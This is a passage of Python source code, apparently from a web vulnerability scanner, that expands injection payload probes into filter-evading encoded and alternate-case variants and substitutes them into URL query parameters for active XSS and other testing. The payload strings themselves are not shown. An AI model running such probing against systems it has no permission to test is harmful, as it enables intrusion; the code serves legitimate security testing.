        variants.extend([payload.replace(" ", "/**/"), payload.replace(" ", "%09"), payload.replace(" ", "+")])
    if any(char.isalpha() for char in payload):
        variants.append(_alternate_case(payload))
    return dedupe_values(variants)


def contextual_xss_payloads() -> list[PayloadProbe]:
    """Return context-breaker XSS canaries grouped by reflection context."""
    probes: list[PayloadProbe] = []
    for context, payloads in XSS_CONTEXTUAL_PAYLOADS.items():
        for payload in payloads:
            probes.append(PayloadProbe("xss", payload, f"{context} context canary", source="portswigger-context-model"))
    return probes


def family_payloads(family: str, *, include_encoded: bool = True) -> list[PayloadProbe]:
    """Return payload probes for a single family, optionally expanding encodings."""
    base = [probe for probe in safe_active_payloads() + contextual_xss_payloads() + list(CUSTOM_PAYLOAD_CONTEXT.get()) if probe.family == family]
    if not include_encoded:
        return base

    expanded: list[PayloadProbe] = []
    for probe in base:
        for variant in encoded_variants(probe.payload):
            expanded.append(
                PayloadProbe(
                    family=probe.family,
                    payload=variant,
                    note=probe.note if variant == probe.payload else f"{probe.note}; encoded variant",
                    destructive=probe.destructive,
                    target_params=probe.target_params,
                    source=probe.source,
                )
            )
    return dedupe_probes(expanded)


def active_family_payloads(
    family: str,
    *,
    parameter: str | None = None,
    include_encoded: bool = True,
    include_time: bool = True,
    limit: int | None = None,
) -> list[PayloadProbe]:
    """Return bounded payload probes with parameter affinity ordering."""
    probes = family_payloads(family, include_encoded=include_encoded)
    if not include_time:
        probes = [probe for probe in probes if "time delay" not in probe.note and "delay" not in probe.note]
    if parameter:
        parameter_lower = parameter.lower()
        probes = sorted(
            probes,
            key=lambda probe: (
                0 if probe.target_params and parameter_lower in probe.target_params else 1,
                1 if probe.destructive else 0,
                len(probe.payload),
            ),
        )
    if limit is not None:
        return probes[:limit]
    return probes


def payload_pairs(
    family: str,
    *,
    parameter: str | None = None,
    include_encoded: bool = True,
    include_time: bool = True,
    limit: int | None = None,
) -> list[tuple[str, str]]:
    return [
        (probe.payload, probe.note)
        for probe in active_family_payloads(
            family,
            parameter=parameter,
            include_encoded=include_encoded,
            include_time=include_time,
            limit=limit,
        )
    ]


def dedupe_values(values: list[str]) -> list[str]:
    seen: set[str] = set()
    output: list[str] = []
    for value in values:
        if value in seen:
            continue
        seen.add(value)
        output.append(value)
    return output


def dedupe_probes(probes: list[PayloadProbe]) -> list[PayloadProbe]:
    seen: set[tuple[str, str, str]] = set()
    output: list[PayloadProbe] = []
    for probe in probes:
        key = (probe.family, probe.payload, probe.note)
        if key in seen:
            continue
        seen.add(key)
        output.append(probe)
    return output


def _alternate_case(value: str) -> str:
    output = []
    upper = True
    for char in value:
        if char.isalpha():
            output.append(char.upper() if upper else char.lower())
            upper = not upper
        else:
            output.append(char)
    return "".join(output)


def replace_query_parameter(url: str, parameter: str, value: str) -> str:
    parsed = urlparse(url)
    query = parse_qsl(parsed.query, keep_blank_values=True)
    replaced = [(key, value if key == parameter else existing) for key, existing in query]
    return urlunparse(parsed._replace(query=urlencode(replaced, doseq=True)))